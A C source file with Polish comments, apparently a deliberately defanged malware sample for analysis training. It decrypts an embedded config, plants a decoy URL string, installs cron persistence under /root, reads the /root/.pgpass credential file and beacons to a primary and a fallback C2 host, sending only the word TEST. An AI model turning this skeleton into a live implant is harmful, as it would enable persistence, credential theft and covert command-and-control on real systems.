/* Nieszkodliwa próbka Bossa: działa w kontenerze bez wyjścia do internetu, czyta przynętę i wysyła stałe słowo TEST. */
#include <netdb.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>

static const uint8_t DANE[128] = {
#include "dane.inc"
};
/* Tekst, którego program nigdy nie używa: fałszywy trop dla analizy samych ciągów. */
static const char *volatile TROP = "http://aktualizacje.producent.example/sprawdz";

struct konf { char znacznik[4]; uint16_t port; uint16_t przerwa; char host[40]; char zapas[40]; char kampania[16]; char sciezka[24]; };

__attribute__((noinline)) static void odszyfruj(uint8_t *cel, const uint8_t *zr, size_t n, uint32_t z) {
    for (size_t i = 0; i < n; i++) {
        z = z * 0x19660Du + 0x3C6EF35Fu;
        cel[i] = zr[i] ^ (uint8_t) (z >> 24);
    }
}

__attribute__((noinline)) static int zglos(const char *host, int port, const char *sc) {
    char p[8], b[256];
    struct addrinfo w = {.ai_family = AF_INET, .ai_socktype = SOCK_STREAM}, *r;
    snprintf(p, sizeof p, "%d", port);
    if (getaddrinfo(host, p, &w, &r)) return 0;
    int s = socket(r->ai_family, r->ai_socktype, 0), ok = s >= 0 && connect(s, r->ai_addr, r->ai_addrlen) == 0;
    freeaddrinfo(r);
    if (ok) {
        int n = snprintf(b, sizeof b, "POST %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: libcache/1.4\r\nContent-Length: 4\r\nConnection: close\r\n\r\nTEST", sc, host);
        ok = write(s, b, n) == n;
        while (read(s, b, sizeof b) > 0) {}
    }
    if (s >= 0) close(s);
    return ok;
}

__attribute__((noinline)) static void utrwal(void) {
    mkdir("/root/.cache", 0700);
    FILE *f = fopen("/root/.cache/libcache", "w");
    if (f) { fputs("#!/bin/sh\necho TEST\n", f); fclose(f); chmod("/root/.cache/libcache", 0755); }
    f = fopen("/etc/crontabs/root", "a");
    if (f) { fputs("*/20 * * * * /root/.cache/libcache\n", f); fclose(f); }
}

int main(void) {
    struct konf *k = malloc(sizeof *k);
    if (!TROP || !k) return 1;
    odszyfruj((uint8_t *) k, DANE, sizeof DANE, ZIARNO);
    if (memcmp(k->znacznik, "LAB2", 4)) return 4;
    utrwal();
    FILE *f = fopen("/root/.pgpass", "r");
    if (f) { char t[64]; if (fgets(t, sizeof t, f)) memset(t, 0, sizeof t); fclose(f); }
    for (int i = 0; i < 3; i++) {
        if (!zglos(k->host, k->port, k->sciezka)) zglos(k->zapas, k->port, k->sciezka);
        sleep(k->przerwa);
    }
    free(k);
    return 0;
}
